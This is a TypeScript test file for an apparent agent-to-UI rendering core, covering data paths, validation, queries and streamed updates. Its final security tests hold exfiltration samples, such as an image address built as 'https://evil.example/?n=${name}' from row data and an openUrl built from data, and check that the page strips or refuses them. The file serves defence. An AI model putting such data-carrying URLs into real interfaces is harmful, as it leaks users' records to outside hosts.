// The page's own A2UI core, without a browser: data paths, functions, bindings, and what the server refuses.
import assert from 'node:assert/strict'
import { computed, nextTick } from 'vue'
import { DataModel } from '../src/render/data-model'
import { Surface } from '../src/render/surface'
import { queryRows } from '../src/data'
import { validateRender } from '../src/validate'
import { tidyComponent } from '../src/ids'
import { screenOf } from '../src/changes'
import { parsePartial } from '../src/render/partial'
import { createScreen } from '../src/render/session'
import { defineCatalog } from '../src/defineCatalog'
import { useLibrary } from '../src/render/catalog'
import { away, dayOf, isoDay, read, today } from '../src/render/value'
import {
  activityOf,
  agendaDays,
  compareRows,
  fieldsOf,
  pick,
  rankingOf,
  spanOf,
} from '../src/render/views'

let count = 0
const is = (got: unknown, want: unknown, what: string) => {
  count++
  assert.deepEqual(got, want, what)
}
const at = (path: string) => ({ '@path': path })
const call = (name: string, args: object) => ({ '@call': name, args })

// Data: what was written, what is around it and what is inside it update; the rest doesn't.
const data = new DataModel()
const rows = [
  { id: 1, a: { b: 1 } },
  { id: 2, a: { b: 2 } },
]
data.set('/rows', rows)
let runs = 0
const other = computed(() => (runs++, data.read('/rows/1/id')))
const inside = computed(() => data.read('/rows/0/a/b'))
const list = computed(() => data.read('/rows') as object[])
const before = [other.value, inside.value, list.value]
data.set('/rows/0/a', { b: 5 })
is(before.slice(0, 2), [2, 1], 'reads')
is([other.value, inside.value, runs], [2, 5, 1], 'only what changed updates')
is(list.value === before[2], false, 'the list is a new one')
is(list.value[1], data.get('/rows/1'), 'and its rows are the same objects')
is(rows[0]!.a.b, 1, "the app's own rows are never written to")
data.set('/new/0/x~1y', 1)
is(data.get('/new'), [{ 'x/y': 1 }], 'makes what is missing')
data.set('/new/0', null)
data.set('/gone', null)
is([data.get('/new'), data.get('/gone')], [[undefined], undefined], 'null removes')
for (const bad of ['/__proto__/x', '/a/constructor', '/rows/x', '/rows/99999', '/rows/0/id/x'])
  assert.throws(() => data.set(bad, 1), bad)

// Functions and bindings.
const surface = new Surface('s', () => {})
surface.data.set('/', {
  n: 1234.5,
  d: '2026-12-05',
  dt: '2026-12-05T23:30:00+02:00',
  'a/b': 'slash',
  rows: [{ t: 'one' }],
})
const text = (value: string, base = '/') => surface.resolve(call('formatString', { value }), base)
is(text('Hi ${/a~1b}, ${n} ${/none}é'), 'Hi slash, 1234.5 é', 'paths in a text')
is(text('\\${n} ${{'), undefined, 'a broken text draws nothing')
is(text("${formatDate(value: ${/d}, format: 'yyyy/M/d HH:mm')}"), '2026/12/5 00:00', 'calls')
is(
  text('${formatDate(value: /dt, format: "d \'at\' h:mm a")}'),
  '5 at 11:30 PM',
  'hours as written',
)
is(text('${t} ${@index(offset: 1)}', '/rows/0'), 'one 1', "an item's own path")
is(surface.resolve(call('regex', { value: 'a', pattern: 'a' })), undefined, 'no regex on the page')
is(surface.resolve({ a: [at('/n')], b: 1 }), { a: [1234.5], b: 1 }, 'bindings at any depth')

// A component the page doesn't fully know still draws.
is(surface.put({ id: 'x', component: 'Nope' }), false, 'an unknown component')
is(surface.put({ id: 'x', component: 'Column', children: ['x'] }), false, 'inside itself')
is(
  surface.put({ id: 'x', component: 'Input', modelValue: at('/n'), nope: 1 }),
  true,
  'unknown prop',
)
const bound = surface.bind(surface.component('x').value!, '/')
is(
  Object.keys({ ...bound.fixed, ...bound.read() }).sort(),
  ['modelValue', 'setModelValue'],
  'props',
)

// The server says no to what would draw nothing.
const errors = (...components: Record<string, unknown>[]) => {
  const root = { id: 'root', component: 'Page', title: 'T', children: ['a'] }
  const result = validateRender({ surfaceId: 's', components: [root, ...components] })
  return result.ok ? [] : result.errors
}
const column = (id: string, children: unknown) => ({ id, component: 'Column', children })
is(errors(column('a', ['a'])), ['"a" contains itself, so it is never shown.'], 'inside itself')
is(
  errors({ id: 'a', component: 'Text', text: call('regex', { value: 'a', pattern: 'a' }) }),
  ['"a".text: there is no function "regex".'],
  'no regex',
)
is(
  errors({ id: 'a', component: 'Text', text: call('formatString', { value: '${x' }) }).length,
  1,
  'text',
)
is(
  errors(
    column('a', { componentId: 'b', path: '/thread' }),
    column('b', ['t', 'r']),
    { id: 't', component: 'Text', text: at('text') },
    column('r', { componentId: 'b', path: 'replies' }),
  ),
  [],
  'a thread of replies may repeat itself',
)
// The ready-made views, from plain rows and field names.
const on = (n: number) => isoDay(today() + n)
is([dayOf('2026-03-29') - dayOf('2026-03-28'), away(0), away(1)], [1, 'today', 'tomorrow'], 'days')
is(
  [read('in_progress').kind, read(null).text, read('2026-02-31').kind],
  ['tag', '—', 'date'],
  'read',
)
is(
  [pick({ a: 1 }, 'a'), pick({ a: 1 }, 'host'), pick({ a: 1 }, 'Two words')],
  [1, undefined, 'Two words'],
  'pick',
)
is(
  fieldsOf(undefined, [{ id: 1, spaceId: 2, title: 'x', dueDate: '' }], ['title']).map(
    (f) => f.label,
  ),
  ['Due date'],
  'no ids, nothing twice',
)
const agenda = agendaDays(
  [
    { id: 1, on: on(12), t: 'c' },
    { id: 2, on: on(1), until: on(5), t: 'a' },
    { id: 3, on: on(2), t: 'b' },
    { id: 4, on: null, t: 'd' },
  ],
  { date: 'on', end: 'until', title: 't' },
)
is(
  agenda.map((d) => [
    d.day == null ? null : d.day - today(),
    d.free,
    d.rows.map((r) => r.title).join(''),
  ]),
  [
    [0, 0, ''],
    [1, 0, 'a'],
    [2, 0, 'b'],
    [12, 6, 'c'],
    [null, 0, 'd'],
  ],
  'agenda: today is there, a day something runs through is not free, undated last',
)
is(spanOf(on(-1), on(2))!.done, 0.375, 'a day and a half of four')
is(spanOf('soon', null), null, 'no dates, no line')
const log = activityOf(
  [
    { id: 1, t: 'a', by: 'x', made: on(-2), done: on(0) },
    { id: 2, t: 'b', by: 'x', made: on(-2), done: on(3) },
  ],
  { title: 't', person: 'by' },
  [
    { date: 'made', label: 'Made' },
    { date: 'done', label: 'Done' },
  ],
)
is(
  log.days.map((d) => d.runs.map((r) => `${r.label} ${r.tone} ${r.list.length}`)),
  [['Done success 1'], ['Made muted 2']],
  'activity: newest first, runs folded, nothing from the future',
)
const compared = compareRows(
  [
    { a: 1, b: 'x', c: 10 },
    { a: 1, b: 'y', c: 5 },
  ],
  [{ field: 'a' }, { field: 'b' }, { field: 'c', better: 'lower' }],
)
is(
  compared.map((r) => [r.field.field, r.same, r.values.map((v) => v.best)]),
  [
    ['b', false, [false, false]],
    ['c', false, [false, true]],
    ['a', true, [false, false]],
  ],
  'compare: differences first',
)
is(
  compareRows([{ a: null, b: null }, { b: 'x' }], [{ field: 'a' }, { field: 'b' }]).map(
    (r) => r.field.field,
  ),
  ['b'],
  'compare: a row empty everywhere is left out',
)
is(
  fieldsOf(['assignee', 'due', { field: 'host', format: 'text' }], [], []).map((f) => f.format),
  ['person', undefined, 'text'],
  'a person is known by the field name, unless the model says otherwise',
)
const ranked = rankingOf(
  [
    { who: null, s: 'open', n: 9 },
    { who: 'x', s: 'open', n: 2 },
    { who: 'y', s: 'open', n: 4 },
    { who: 'x', s: 'late', n: 3 },
  ],
  { title: 'who', value: 'n', split: 's' },
)
is(
  ranked.rows.map((r) => `${r.title} ${r.value} ${r.parts.map((p) => p.label + p.value).join()}`),
  ['x 5 Late3,Open2', 'y 4 Open4', ' 9 Open9'],
  'ranking: added up, most first, late first in each bar, nobody last',
)
const some = [{ d: null }, { d: '2026-01-02' }]
const found = (where: object) =>
  (queryRows(some, { path: '/q', source: 's', where } as never) as unknown[]).length
is(
  [
    found({ d: [null] }),
    found({ d: null }),
    found({ d: { lte: '2027-01-01' } }),
    found({ d: { lte: null } }),
  ],
  [1, 2, 1, 2],
  'an empty field can be asked for, and is in no range',
)
is(agenda[3]!.freeFrom - today(), 6, 'agenda: the free stretch starts the day after')
is(
  queryRows([{ s: 'A' }, { s: 'B' }], {
    path: '/q',
    source: 's',
    where: { s: ['B', 'A'] },
    groupBy: 's',
    measures: [{ op: 'count', as: 'n' }],
  }),
  [
    { s: 'B', n: 1 },
    { s: 'A', n: 1 },
  ],
  'groups keep the order they were asked for in',
)
is(
  compareRows([{ n: 32.84 }, { n: 28 }], [{ field: 'n' }])[0]!.values.map((v) => v.text),
  ['32.8', '28.0'],
  'compared numbers share their decimals',
)
const view = (props: object) => errors({ id: 'a', ...props }).length
is(view({ component: 'Agenda', items: at('/x'), date: 'on', title: 't' }), 0, 'an agenda')
is(view({ component: 'Activity', items: at('/x'), title: 't' }), 1, 'activity with no dates')
is(
  view({ component: 'Record', item: at('/x/0'), title: at('/x/0/t') }) > 0,
  true,
  'a binding for a name',
)
// Names: a wrong field, value, action or path would draw nothing and say nothing.
const sources = {
  bookings: {
    fields: {
      title: 'text',
      host: 'text',
      status: ['pending', 'confirmed'],
      paid: 'boolean',
      guests: 'number',
      start: 'date',
    },
  },
} as const
const screen = (queries: object[], components: object[], data = {}) => {
  const root = { id: 'root', component: 'Page', title: 'T', children: ['a'] }
  const result = validateRender(
    { surfaceId: 's', data, queries, components: [root, ...components] } as never,
    { sources, actions: ['confirm'] },
  )
  return result.ok ? [] : result.errors
}
const q = (more: object = {}) => ({ path: '/b', source: 'bookings', ...more })
const table = (more: object = {}, col: object = {}) => [
  { id: 'a', component: 'DataTable', data: at('/b'), rowKey: 'id', columns: ['c'], ...more },
  { id: 'c', component: 'TableColumn', field: 'host', label: 'Host', ...col },
]
const says = (errors: string[], text: string) => {
  count++
  assert.ok(errors.length === 1 && errors[0]!.includes(text), `${text}\n${errors.join('\n')}`)
}
is(screen([q({ where: { status: ['pending', null], host: '' } })], table()), [], 'a good table')
says(screen([q({ where: { hosst: 'x' } })], table()), 'Did you mean "host"?')
says(screen([q({ where: { status: 'done' } })], table()), 'Its values: "pending", "confirmed"')
says(screen([q({ where: { paid: 'true' } })], table()), 'write it without quotes')
says(screen([q({ where: { start: { from: 'x' } } })], table()), 'filters start with "from"')
says(screen([q({ sort: [{ field: 'nope' }] })], table()), 'sorts by "nope"')
says(
  screen(
    [q({ groupBy: 'host:week', measures: [{ op: 'count', as: 'n' }] })],
    table({ rowKey: 'host' }),
  ),
  "isn't a date",
)
says(
  screen(
    [q({ groupBy: 'host', measures: [{ op: 'sum', field: 'title', as: 'n' }] })],
    table({ rowKey: 'host' }),
  ),
  "isn't a number",
)
says(screen([q(), q({ limit: 1 })], table()), 'one hides the other')
says(screen([{ path: '/b', source: 'booking' }], table()), 'Did you mean "bookings"?')
says(screen([q()], table({ data: at('/zz') })), 'nothing writes it')
says(screen([q()], table({}, { field: 'gests' })), 'Did you mean')
is(
  screen(
    [q()],
    table({}, { field: 'actions', cellTemplate: 't' }).concat({
      id: 't',
      component: 'Text',
      text: at('title'),
    } as never),
  ),
  [],
  'a column of its own',
)
says(
  screen(
    [q()],
    table({}, { cellTemplate: 't' }).concat({
      id: 't',
      component: 'Text',
      text: call('formatString', { value: 'for ${gests}' }),
    } as never),
  ),
  'reads "gests"',
)
says(
  screen([q()], table({ onRowClick: { event: { name: 'confrm', context: {} } } })),
  'Did you mean "confirm"?',
)
says(
  screen(
    [q()],
    table({ onRowClick: { event: { name: 'confirm', context: { id: at('/event/idd') } } } }),
  ),
  'reads "idd"',
)
says(
  screen(
    [q()],
    [
      { id: 'a', component: 'Column', children: { componentId: 'i', path: '/b' } },
      { id: 'i', component: 'Column', children: ['t'] },
      { id: 't', component: 'Text', text: at('naem') },
    ],
  ),
  'reads "naem"',
)
const grouped = q({ groupBy: 'start:week', measures: [{ op: 'count', as: 'n' }] })
const chart = (y: string) => ({
  id: 'a',
  component: 'Chart',
  type: 'bar',
  data: at('/b'),
  x: 'start',
  y,
  label: 'L',
})
is(screen([grouped], [chart('n')]), [], 'a chart of a grouped query')
says(screen([grouped], [chart('count')]), 'It has: start, n')
says(
  screen(
    [q({ measures: [{ op: 'count', as: 'n' }] })],
    [{ id: 'a', component: 'Stat', label: 'L', value: at('/b/total') }],
  ),
  'reads "total"',
)
// Paths the screen writes itself.
const filter = [
  { id: 'a', component: 'Column', children: ['s', 'd'] },
  { id: 's', component: 'Input', modelValue: at('/filters/q') },
  { ...table()[0], id: 'd' },
  table()[1]!,
]
is(screen([q({ where: { title: { contains: at('/filters/q') } } })], filter), [], 'a search box')
says(
  screen([q({ where: { title: { contains: at('/filters/x') } } })], filter),
  'Did you mean "/filters/q"?',
)
// A slip with one meaning is read as meant, on the server and the page alike.
is(
  tidyComponent({
    id: 'a',
    children: 'b',
    text: { call: 'formatDate', args: { value: { path: 'start' } }, returnType: 'string' },
    items: [{ componentId: 'c', '@path': '/b' }],
    link: { path: '/x', label: 'X' },
  }),
  {
    id: 'a',
    children: ['b'],
    text: { '@call': 'formatDate', args: { value: { '@path': 'start' } } },
    items: { componentId: 'c', path: '/b' },
    link: { path: '/x', label: 'X' },
  },
  'tidied',
)
const plain = { id: 'a', component: 'Text', text: at('/x') }
is(tidyComponent(plain) === plain, true, 'nothing to tidy, nothing copied')
is(
  queryRows(
    [{ d: '2026-02-01' }, { d: null }, { d: '2026-01-01' }],
    q({
      measures: [
        { op: 'min', field: 'd', as: 'first' },
        { op: 'max', field: 'd', as: 'last' },
      ],
    }) as never,
  ),
  { first: '2026-01-01', last: '2026-02-01' },
  'the first and last date',
)
is(
  errors(
    { id: 'a', component: 'Column', children: ['log-in', 'b'] },
    { id: 'b', component: 'Text', text: 'b' },
    { id: 'log-in', component: 'Text', text: 'a' },
  ).filter((e) => /identifier|no component has/.test(e)),
  [],
  'ids with a dash are read as meant',
)

// A follow-up call that sends only what changes.
const first = {
  surfaceId: 's',
  data: { view: { tab: 'all', q: '' } },
  queries: [
    { path: '/rows', source: 'stays', where: { title: { contains: at('/view/q') } } },
    { path: '/old', source: 'stays' },
  ],
  components: [
    { id: 'root', component: 'Page', title: 'Stays', children: ['search', 'card'] },
    { id: 'search', component: 'Input', placeholder: 'Search', modelValue: at('/view/q') },
    { id: 'card', component: 'Card', children: ['table'] },
    { id: 'table', component: 'DataTable', data: at('/rows'), rowKey: 'id', columns: ['c'] },
    { id: 'c', component: 'TableColumn', field: 'title', label: 'Stay' },
  ],
}
const change = (o: object) => ({ surfaceId: 's', update: true, ...o })
const idsOf = (s: any) => s.components.map((c: any) => c.id)
is(screenOf([first]) === first, true, 'a whole call is its own screen')
is(screenOf([change({ components: [] })]), null, 'a change needs a screen')
is(screenOf([{ ...first, surfaceId: 'x' }, change({})]), null, 'of the same name')
const renamed: any = screenOf([first, change({ components: [{ id: 'c', label: 'Name' }] })])
is(renamed.components[4], { ...first.components[4], label: 'Name' }, 'one prop changes')
is(idsOf(renamed), idsOf(first), 'the rest stays')
is(
  renamed.queries.map((q: any) => q.path),
  ['/rows'],
  'a query nothing reads goes',
)
const dropped: any = screenOf([
  first,
  change({
    components: [{ id: 'root', children: ['card'], title: null }],
  }),
  change({
    data: { view: { tab: 'mine' } },
    components: [{ id: 'table', component: 'EmptyState', title: 'None' }],
  }),
])
is(idsOf(dropped), ['root', 'card', 'table'], 'what nothing places goes, step by step')
is('title' in dropped.components[0], false, 'null takes a prop away')
is(dropped.components[2], { id: 'table', component: 'EmptyState', title: 'None' }, 'another kind')
is(dropped.data, { view: { tab: 'mine', q: '' } }, 'values merge')

const stays = defineCatalog({
  sources: { stays: { description: 'Stays.', fields: { id: 'text', title: 'text' } } },
  components: {
    StayMap: {
      description: 'Stays on a map.',
      props: {
        zoom: { type: 'number', min: 1, max: 5, description: 'How close.' },
        day: { type: 'date', min: '2026-01-01' },
        view: { type: ['week', 'month'], description: 'The span.' },
        note: 'text',
      },
    },
  },
})
const whole = { ...first, queries: first.queries.slice(0, 1) }
is(await stays.check(whole), { ok: true }, 'the whole screen')
is(await stays.check(JSON.stringify(whole)), { ok: true }, 'as text')
const label = change({ components: [{ id: 'c', label: 'Name' }] })
is(await stays.check(label, { previous: [JSON.stringify(whole)] }), { ok: true }, 'a change')
is((await stays.check(label)).errors?.[0]?.includes('without "update"'), true, 'with no screen')
is(
  (await stays.check(change({ components: [{ id: 'c', field: 'titel' }] }), { previous: [whole] }))
    .ok,
  false,
  'a change is checked with the screen around it',
)
is(
  (
    await stays.check(change({ components: [{ id: 'new', component: 'Text', text: 'x' }] }), {
      previous: [whole],
    })
  ).errors?.[0]?.includes('not inside root'),
  true,
  'a part it adds must be placed',
)
// A refused call counts: the next one sends only the fix, with the id as it was written.
const dashed = {
  ...whole,
  components: whole.components
    .map((c) => (c.id === 'c' ? { ...c, id: 'the-col', field: 'titel' } : c))
    .map((c) => (c.id === 'table' ? { ...c, columns: ['the-col'] } : c)),
}
const refused = await stays.check(dashed)
is(refused.errors?.[0]?.includes('the-col'), true, 'errors use the ids as written')
is(
  await stays.check(change({ components: [{ id: 'the-col', field: 'title' }] }), {
    previous: [dashed],
  }),
  { ok: true },
  'a fix alone',
)
const sent: unknown[] = [whole]
const checking = stays.check(label, { previous: sent })
sent.push(label, { surfaceId: 's', components: [] })
is(await checking, { ok: true }, 'the list may grow while a call is checked')
// "Me" is nobody's name.
const people = (fields: object) =>
  defineCatalog({ sources: { stays: { description: 'Stays.', fields: fields as never } } }).check({
    ...whole,
    queries: [{ path: '/rows', source: 'stays', where: { guest: 'me' } }],
  })
const fields = { id: 'text', title: 'text', guest: 'text' }
is(JSON.stringify(await people(fields)).includes("person's own name"), true, 'me is refused')
is(
  JSON.stringify(await people({ ...fields, mine: 'boolean' })).includes('\\"mine\\": true'),
  true,
  'me is pointed at the field for it',
)
for (const dir of ['asc', 'desc'] as const)
  is(
    (
      queryRows([{ d: null }, { d: '2026-01-02' }, { d: '2026-01-01' }, {}], {
        path: '/x',
        source: 'x',
        sort: [{ field: 'd', dir }],
      }) as any[]
    ).map((r) => r.d?.slice(-1) ?? '-'),
    dir === 'asc' ? ['1', '2', '-', '-'] : ['2', '1', '-', '-'],
    `no date comes last, ${dir}`,
  )
is(
  (
    queryRows(
      Array.from({ length: 742 }, () => ({})),
      { path: '/x', source: 'x' },
    ) as any[]
  ).length,
  742,
  'a long list is whole',
)
// Limits on an app's own props.
const map = async (props: object) =>
  (
    await stays.check({
      surfaceId: 'm',
      components: [
        { id: 'root', component: 'Page', title: 'Map', children: ['m'] },
        { id: 'm', component: 'StayMap', ...props },
      ],
    })
  ).errors ?? []
is(await map({ zoom: 5, day: '2026-02-01', view: 'week' }), [], 'inside the limits')
is(
  await map({ zoom: at('/view/zoom'), note: 'x' }).then((e) => e.some((x) => /range/.test(x))),
  false,
  'a binding',
)
for (const [props, want] of [
  [{ zoom: 9 }, 'from 1 to 5'],
  [{ day: 'tomorrow' }, 'YYYY-MM-DD'],
  [{ day: '2025-02-01' }, '2026-01-01 or more'],
  [{ view: 'year' }, 'week'],
] as const)
  is(
    (await map(props)).some((e) => e.includes(want)),
    true,
    `refuses ${JSON.stringify(props)}`,
  )
is(
  (await stays.prompt()).includes(
    'zoom:number(1…5) (How close), day:date(2026-01-01…), view:week|month (The span), note:text',
  ),
  true,
  'the prompt says the limits',
)

// The page: a change streams in on top of what is shown.
useLibrary({}, () => ({}), {}, {})
const asked: any[] = []
let answer: (q: any) => unknown = () => []
const page = createScreen(() => {}, { load: (q) => (asked.push(q), answer(q)) })
page.apply(whole, true)
const shown = page.surface.value!
is(asked.length, 1, 'loads once')
shown.data.set('/view/q', 'ann')
await nextTick()
is(asked.at(-1).where, { title: { contains: 'ann' } }, 'a query follows its control')
page.apply(change({ components: [{ id: 'c' }] }), false, [whole])
is(shown.component('c').value?.props.label, 'Stay', 'a half-written part waits')
page.apply(change({ components: [{ id: 'c', label: 'Name' }] }), true, [whole])
is(shown.component('c').value?.props.label, 'Name', 'then it changes')
is(page.surface.value === shown, true, 'the screen stays')
is([asked.length, shown.data.get('/view/q')], [2, 'ann'], 'no reload, and what was typed stays')
// A query that is replaced stops following, and only the newest answer shows.
const slow: ((rows: unknown) => void)[] = []
answer = () => new Promise((done) => slow.push(done))
const sorted = change({ queries: [{ ...whole.queries[0], limit: 5 }] })
page.apply(sorted, true, [whole])
shown.data.set('/view/q', 'bo')
await nextTick()
is(asked.length, 4, 'the old query no longer loads')
slow[1]!([{ id: 'new' }])
slow[0]!([{ id: 'old' }])
await new Promise((done) => setTimeout(done))
is(shown.data.get('/rows'), [{ id: 'new' }], 'a slow old answer is dropped')
is(page.loading.value, 0, 'nothing left loading')
// Parts that swap places: each is inside the other until both are updated.
const nest = (a: string[], b: string[], root: string) => ({
  surfaceId: 'n',
  components: [
    { id: 'root', component: 'Column', children: [root] },
    { id: 'a', component: 'Column', children: a },
    { id: 'b', component: 'Column', children: b },
  ],
})
page.apply(nest(['b'], [], 'a'), true)
page.apply({ ...nest([], ['a'], 'b'), components: nest([], ['a'], 'b').components.reverse() }, true)
is(page.surface.value!.component('b').value?.props.children, ['a'], 'parts trade places')
page.close()

// Queries on real data: gaps, dates with a time, lists of values, big tables.
const ask = (all: object[], q: object, fields = {}) =>
  queryRows(all as never, { path: '/x', source: 's', ...q } as never, fields) as any
is(
  ask([{ n: 10 }, { n: null }, { n: 20 }, { n: '' }], {
    measures: [
      { op: 'avg', field: 'n', as: 'avg' },
      { op: 'min', field: 'n', as: 'min' },
    ],
  }),
  { avg: 15, min: 10 },
  'an empty value is not 0',
)
is(
  ask(
    [{ p: 0.125 }, { p: 0.25 }],
    { measures: [{ op: 'avg', field: 'p', as: 'v' }] },
    { p: 'percent' },
  ),
  { v: 0.1875 },
  'an average percent keeps its decimals',
)
is(
  ask([], {
    measures: [
      { op: 'sum', field: 'n', as: 'sum' },
      { op: 'max', field: 'n', as: 'max' },
    ],
  }),
  { sum: 0, max: null },
  'no rows add up to 0, and have no most',
)
const weekly = { groupBy: 'd:week', measures: [{ op: 'count', as: 'c' }] }
is(
  ask([{ d: '2026-12-09T10:00:00Z' }, { d: null }, { d: 'soon' }, { d: '2026-12-07' }], weekly),
  [
    { d: '2026-12-07', c: 2 },
    { d: null, c: 2 },
  ],
  'weeks of dates with a time, and of none',
)
const timed = [{ d: '2026-12-28T10:00:00Z' }]
for (const [d, n] of [
  [{ lte: '2026-12-28' }, 1],
  [{ gt: '2026-12-28' }, 0],
  [{ lt: '2026-12-28' }, 0],
  [{ gte: '2026-12-28' }, 1],
  ['2026-12-28', 1],
  [['2026-12-28'], 1],
  ['2026-12-27', 0],
] as const)
  is(ask(timed, { where: { d } }).length, n, `a day against a time: ${JSON.stringify(d)}`)
is(ask([{ a: 1 }], { where: { who: [null] } }).length, 1, 'a missing field is empty')
is(ask([{ id: 5 }, { id: 50 }], { where: { id: '5' } }), [{ id: 5 }], 'an id as text')
is(
  ask([{ r: 'Room 10' }, { r: 'Room 2' }], { sort: [{ field: 'r' }] })[0].r,
  'Room 2',
  'numbers in names',
)
const levels = ['high', 'low', 'none', 'medium', null].map((p) => ({ p }))
const scale = { p: ['low', 'medium', 'high'] }
is(
  ask(levels, { sort: [{ field: 'p' }] }, scale).map((r: any) => r.p),
  ['low', 'medium', 'high', 'none', null],
  "a list's own order",
)
is(
  ask(levels, { groupBy: 'p', measures: [{ op: 'count', as: 'c' }] }, scale).map((r: any) => r.p),
  ['low', 'medium', 'high', 'none', null],
  'groups too',
)
is(
  ask(
    Array.from({ length: 200_000 }, (_, n) => ({ n })),
    { measures: [{ op: 'max', field: 'n', as: 'v' }] },
  ),
  { v: 199_999 },
  'the most of a big table',
)

// Two assistants on one server know only their own components.
const assistant = (name: string) =>
  defineCatalog({
    sources: { a: { description: 'x', fields: { id: 'text' } } },
    components: { [name]: { description: 'Ours.', props: {} } },
  })
const [alpha, beta] = [assistant('AlphaCard'), assistant('BetaCard')]
const withPart = (name: string) => ({
  surfaceId: 's',
  components: [
    { id: 'root', component: 'Page', title: 'T', children: ['c'] },
    { id: 'c', component: name },
  ],
})
is((await alpha.prompt()).includes('BetaCard'), false, "not the other's in the prompt")
is((await beta.prompt()).includes('BetaCard'), true, 'its own')
is((await alpha.check(withPart('BetaCard'))).ok, false, "not the other's in the check")
is((await alpha.check(withPart('AlphaCard'))).ok, true, 'its own in the check')
await assert.rejects(assistant('Button').prompt(), /already in the catalog/)

// Loading, failed and empty are three things.
const ready = { surfaceId: 'l', queries: [{ path: '/r', source: 's' }], components: [{ id: 'root', component: 'Column', children: [] }] } // prettier-ignore
let give: () => unknown = () => undefined
const wait = createScreen(() => {}, { load: () => give() })
const state = () => wait.surface.value!.waitsFor(['/r/0/name'])?.state
const warn = console.warn
const said: string[] = []
console.warn = (m: string) => void said.push(m)
wait.apply(ready, true)
is(state(), 'loading', 'rows not there yet')
give = () => {
  throw new Error('offline')
}
wait.refresh()
is([state(), said.length], ['failed', 1], 'a failed load says so')
give = () => [{ id: 1 }]
wait.surface.value!.reload('/r')
is([state(), wait.surface.value!.data.get('/r')], [undefined, [{ id: 1 }]], 'and loads again')
give = () => []
wait.refresh()
is([state(), wait.surface.value!.data.get('/r')], [undefined, []], 'none is none')

// What the model writes is untrusted. A picture loads by itself, so its address can't carry rows away.
give = () => [{ id: 1, name: 'Alex', photo: 'https://cdn.example/a.png' }]
wait.refresh()
const s2 = wait.surface.value!
const draw = (c: Record<string, unknown>) => {
  s2.put({ id: 'x', ...c })
  const b = s2.bind(s2.component('x').value!, '/r/0')
  return { ...b.fixed, ...b.read() } as Record<string, any>
}
const leak = call('formatString', { value: 'https://evil.example/?n=${name}' })
is(draw({ component: 'Avatar', src: at('photo') }).src, 'https://cdn.example/a.png', "the app's")
is(draw({ component: 'Avatar', src: leak }).src, undefined, 'not one made from rows')
is(draw({ component: 'Image', url: 'https://evil.example/x' }).url, undefined, 'nor written out')
is(draw({ component: 'Image', url: '\\\\evil.example/x' }).url, undefined, 'nor with backslashes')
is(draw({ component: 'Image', url: '/logo.png' }).url, '/logo.png', 'this site is fine')
s2.data.set('/copy', s2.data.get('/r/0'))
is(draw({ component: 'Image', url: at('/copy/photo') }).url, 'https://cdn.example/a.png', 'copied')
is(
  draw({
    component: 'Menu',
    items: [
      { label: 'A', as: 'img', attrs: { src: leak }, items: [{ label: 'B', style: 'x' }] },
      { label: 'C' },
    ],
  }).items,
  [{ label: 'A', items: [{ label: 'B' }] }, { label: 'C' }],
  'items are words, not elements',
)
is(
  draw({
    component: 'Progress',
    value: [
      { value: 1, color: 'url(//e)' },
      { value: 2, color: '#fff' },
    ],
  }).value,
  [{ value: 1 }, { value: 2, color: '#fff' }],
  'a colour is a colour',
)
const same = [{ label: 'A' }]
is(
  draw({ component: 'Menu', items: same }).items === same,
  true,
  'plain items are left as they are',
)

// Nothing the screen does by itself runs an action, and a query's place is only the app's to fill.
const ran: string[] = []
const auto = createScreen((a) => void ran.push(a.name), { load: () => [{ id: 1 }] })
auto.apply({ ...ready, surfaceId: 'e', data: { r: [{ id: 'made up' }], ok: 1 } }, true)
const e = auto.surface.value!
is([e.data.get('/r'), e.data.get('/ok')], [[{ id: 1 }], 1], 'no made-up rows')
const event = { event: { name: 'remove', context: {} } }
e.put({ id: 'x', component: 'Avatar', onLoad: event, onClick: event })
const act = e.bind(e.component('x').value!, '/').fixed as Record<string, () => void>
act.onLoad!()
is(ran, [], 'loading a picture is no click')
act.onClick!()
is(ran, ['remove'], 'a click is')
auto.close()
wait.close()
console.warn = warn
const blocked = async (c: object, words: RegExp) => {
  const r = await alpha.check({
    surfaceId: 's',
    components: [
      { id: 'root', component: 'Page', title: 'T', children: ['c'] },
      { id: 'c', ...c },
    ],
  })
  is([r.ok, words.test(r.errors?.join() ?? '')], [false, true], `refuses ${JSON.stringify(c)}`)
}
await blocked({ component: 'Avatar', name: 'A', src: 'https://x.example/a.png' }, /another site/)
await blocked({ component: 'Avatar', name: 'A', src: leak }, /another site/)
await blocked({ component: 'Avatar', name: 'A', onLoad: event }, /only runs when the person/)
await blocked(
  {
    component: 'Button',
    text: 'Go',
    onClick: {
      functionCall: call('openUrl', {
        url: call('formatString', { value: 'https://x.example/?n=${/a}' }),
      }),
    },
  },
  /can't be made from data/,
)
await blocked({ component: 'Text', text: 'x'.repeat(400_000) }, /too large/)

// Arguments broken early on don't freeze the page.
const from = performance.now()
parsePartial(`{"a": oops ${'"b": [1, 2, 3], '.repeat(20_000)}`)
is(performance.now() - from < 2000, true, 'broken text gives up')
is(parsePartial('{"a": [1, {"b": "c').value, { a: [1, { b: 'c' }] }, 'a cut is closed')
console.log(`core: ${count} checks pass`)
